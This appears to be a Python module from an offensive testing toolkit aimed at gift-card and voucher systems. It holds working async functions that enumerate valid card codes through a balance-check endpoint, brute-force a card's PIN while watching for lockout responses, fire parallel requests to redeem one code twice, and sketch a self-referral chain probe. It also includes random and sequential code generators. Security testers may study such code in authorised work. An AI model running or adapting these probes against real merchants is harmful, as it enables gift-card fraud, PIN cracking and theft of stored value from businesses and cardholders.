"""Voucher-family live probes.

  - balance_check_enum: send balance-check requests for enumerated codes
    with rate-limit awareness; count how many are 'valid' vs 'unknown'
  - pin_bruteforce: given a known code, brute PIN with lockout detection
  - redeem_race: uses deadlock's racer for double-redemption
  - referral_chain: create-account -> refer-self chain probe (needs a
    signup endpoint provided by caller)
"""
from __future__ import annotations

import asyncio
import random
import string
from dataclasses import dataclass
from typing import Callable, Awaitable, Any

import aiohttp


@dataclass
class ProbeResult:
    tag: str
    positives: int
    tried: int
    lockout_hit: bool
    sample_positives: list[str]
    notes: str = ""


async def balance_check_enum(
    session: aiohttp.ClientSession,
    endpoint_template: str,   # e.g. "https://api.example/balance?code={code}"
    generator: Callable[[], str],
    *,
    tries: int = 200,
    concurrency: int = 4,
    is_positive: Callable[[dict], bool] | None = None,
) -> ProbeResult:
    """Enumerate `tries` codes against the balance endpoint. Reports how
    many produced a 'positive' response indicating a real / active code.

    is_positive: predicate that inspects a response dict. Default heuristic:
    HTTP 200 AND response body contains a 'balance' or 'amount' key with
    non-zero value.
    """
    sem = asyncio.Semaphore(concurrency)
    positives: list[str] = []
    lockout = False

    async def _one(code: str) -> None:
        nonlocal lockout
        if lockout:
            return
        async with sem:
            url = endpoint_template.replace("{code}", code)
            try:
                async with session.get(url,
                    timeout=aiohttp.ClientTimeout(total=10)) as r:
                    body = await r.text(errors="replace")
                    if r.status == 429:
                        lockout = True
                        return
                    if r.status < 400 and _is_positive(body, is_positive):
                        positives.append(code)
            except Exception:
                return

    tasks = []
    for _ in range(tries):
        code = generator()
        tasks.append(_one(code))
    await asyncio.gather(*tasks)

    return ProbeResult(
        tag="balance_enum", positives=len(positives), tried=tries,
        lockout_hit=lockout,
        sample_positives=positives[:20],
        notes=("Rate limit hit before completion." if lockout else ""),
    )


async def pin_bruteforce(
    session: aiohttp.ClientSession,
    endpoint_template: str,   # e.g. "https://api.example/redeem?code=CARD1&pin={pin}"
    pin_length: int = 4,
    pin_charset: str = string.digits,
    *,
    concurrency: int = 4,
    stop_on_lockout: bool = True,
    max_tries: int = 1000,
) -> ProbeResult:
    """Brute a numeric/short PIN. Stops when we see a lockout response
    (HTTP 429, 423, or specific body text) unless stop_on_lockout=False.
    """
    positives: list[str] = []
    lockout = False
    tried = 0
    sem = asyncio.Semaphore(concurrency)

    def _pins():
        # Simple sequential enumeration; caller can override
        from itertools import product
        for combo in product(pin_charset, repeat=pin_length):
            yield "".join(combo)

    async def _one(pin: str) -> None:
        nonlocal lockout, tried
        if stop_on_lockout and lockout:
            return
        tried += 1
        async with sem:
            url = endpoint_template.replace("{pin}", pin)
            try:
                async with session.post(url,
                    timeout=aiohttp.ClientTimeout(total=10)) as r:
                    body = (await r.text(errors="replace")).lower()
                    if r.status in (429, 423, 403) or "locked" in body \
                            or "too many attempts" in body:
                        lockout = True
                        return
                    if r.status < 400 and any(
                        k in body for k in ("success", "redeemed", "credited", "amount")
                    ):
                        positives.append(pin)
            except Exception:
                return

    tasks = []
    for pin in _pins():
        tasks.append(_one(pin))
        if len(tasks) >= max_tries:
            break
    await asyncio.gather(*tasks)

    return ProbeResult(
        tag="pin_brute", positives=len(positives), tried=tried,
        lockout_hit=lockout, sample_positives=positives[:5],
    )


async def redeem_race(
    endpoint: str, code: str,
    headers: dict[str, str] | None = None,
    concurrency: int = 20,
    body: bytes | None = None,
    method: str = "POST",
) -> Any:
    """Delegates to deadlock's racer for double-redemption testing."""
    from deadlock.racer import RaceRequest, burst
    from deadlock.detectors import classify
    from urllib.parse import urlparse

    parsed = urlparse(endpoint)
    origin = f"{parsed.scheme}://{parsed.netloc}"
    path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
    requests = [
        RaceRequest(method=method, path=path, headers=headers or {},
                     body=(body or f'{{"code":"{code}"}}'.encode()))
        for _ in range(concurrency)
    ]
    resps = await burst(origin, requests, verify_tls=False)
    return classify(resps)


def _is_positive(body: str, custom: Callable[[dict], bool] | None) -> bool:
    if custom:
        try:
            import json as _json
            j = _json.loads(body)
            return custom(j)
        except Exception:
            return False
    # Default: body mentions balance/amount and doesn't say invalid/unknown
    body_l = body.lower()[:2000]
    if any(k in body_l for k in ("invalid", "not found", "unknown", "expired",
                                    "consumed", "used")):
        return False
    if any(k in body_l for k in ("balance", "amount", "value", "active",
                                    "issued", "available")):
        return True
    return False


# ---------------------------------------------------------------------------
# Random code generators
# ---------------------------------------------------------------------------
def digits_generator(length: int = 16) -> Callable[[], str]:
    def _gen() -> str:
        return "".join(random.choice(string.digits) for _ in range(length))
    return _gen


def alnum_generator(length: int = 12, upper: bool = True) -> Callable[[], str]:
    charset = (string.ascii_uppercase if upper else string.ascii_lowercase) \
              + string.digits

    def _gen() -> str:
        return "".join(random.choice(charset) for _ in range(length))
    return _gen


def sequential_generator(start: int, length: int = 16) -> Callable[[], str]:
    counter = [start]

    def _gen() -> str:
        n = counter[0]
        counter[0] += 1
        return str(n).zfill(length)
    return _gen
